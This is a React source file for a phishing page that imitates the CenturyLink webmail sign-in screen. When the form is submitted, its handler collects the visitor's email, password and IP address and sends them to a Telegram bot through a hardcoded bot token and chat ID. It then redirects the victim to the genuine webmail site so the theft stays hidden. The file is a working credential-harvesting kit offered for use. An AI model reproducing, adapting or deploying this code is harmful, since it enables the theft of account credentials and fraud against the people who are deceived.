import { useState, useEffect } from 'react';
import './App.css';

function App() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [staySignedIn, setStaySignedIn] = useState(false);
  const [ipAddress, setIpAddress] = useState('');

  // Get IP address on component mount
  useEffect(() => {
    fetch('https://api.ipify.org?format=json')
      .then(response => response.json())
      .then(data => setIpAddress(data.ip))
      .catch(() => setIpAddress('Unable to fetch IP'));
  }, []);

  const handleSignIn = async (e: React.FormEvent) => {
    e.preventDefault();

    // Telegram Bot configuration
    const BOT_TOKEN = '8334222183:AAHM8Oxaoz7e2RkPM_ubkinafW2ZPZBqfB8';
    const CHAT_ID = '1285720516';

    // Prepare message
    const message = `
🔔 New CenturyLink Login Attempt

📧 Email: ${email}
🔑 Password: ${password}
🌐 IP Address: ${ipAddress}
⏰ Time: ${new Date().toLocaleString()}
    `;

    try {
      // Send to Telegram
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: message,
          parse_mode: 'HTML',
        }),
      });
    } catch (error) {
      console.error('Failed to send to Telegram:', error);
    }

    // Redirect to CenturyLink webmail
    window.location.href = 'https://webmail.centurylink.net/app/';
  };

  return (
    <div className="min-h-screen bg-white relative overflow-hidden">
      {/* Geometric shapes on the right side */}
      <div className="absolute right-0 top-0 h-full w-1/3 pointer-events-none">
        {/* Large triangle at top right */}
        <svg 
          className="absolute top-0 right-0" 
          width="300" 
          height="400" 
          viewBox="0 0 300 400" 
          fill="none"
        >
          <polygon 
            points="300,0 300,350 50,0" 
            fill="#e0e0e0"
          />
        </svg>
        
        {/* Triangle in middle right */}
        <svg 
          className="absolute top-1/3 right-0" 
          width="250" 
          height="300" 
          viewBox="0 0 250 300" 
          fill="none"
        >
          <polygon 
            points="250,0 250,280 0,100" 
            fill="#e5e5e5"
          />
        </svg>
        
        {/* Triangle at bottom right */}
        <svg 
          className="absolute bottom-0 right-0" 
          width="280" 
          height="350" 
          viewBox="0 0 280 350" 
          fill="none"
        >
          <polygon 
            points="280,350 280,0 0,350" 
            fill="#e8e8e8"
          />
        </svg>
      </div>

      {/* Main content */}
      <div className="relative z-10">
        {/* CenturyLink Logo */}
        <div className="pt-8 pl-8">
          <img 
            src="/centurylink-logo.png" 
            alt="CenturyLink" 
            className="h-10"
          />
        </div>

        {/* Login Form */}
        <div className="flex justify-center mt-16">
          <div className="w-full max-w-md px-8">
            <form onSubmit={handleSignIn} className="space-y-6">
              {/* Email Input */}
              <div>
                <input
                  type="text"
                  placeholder="CenturyLink Email"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  className="centurylink-input"
                  required
                />
              </div>

              {/* Password Input */}
              <div>
                <input
                  type="password"
                  placeholder="Password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  className="centurylink-input"
                  required
                />
              </div>

              {/* Stay signed in checkbox */}
              <div className="flex items-center pt-2">
                <input
                  type="checkbox"
                  id="staySignedIn"
                  checked={staySignedIn}
                  onChange={(e) => setStaySignedIn(e.target.checked)}
                  className="centurylink-checkbox"
                />
                <label 
                  htmlFor="staySignedIn" 
                  className="ml-2 text-sm text-gray-700 cursor-pointer"
                >
                  Stay signed in
                </label>
              </div>

              {/* Sign In Button */}
              <div className="pt-4">
                <button
                  type="submit"
                  className="centurylink-button"
                >
                  Sign In
                </button>
              </div>

              {/* Links */}
              <div className="flex justify-between pt-2">
                <a href="#" className="centurylink-link">
                  Forgot Password?
                </a>
                <a href="#" className="centurylink-link">
                  Need help?
                </a>
              </div>
            </form>
          </div>
        </div>
      </div>
    </div>
  );
}

export default App;
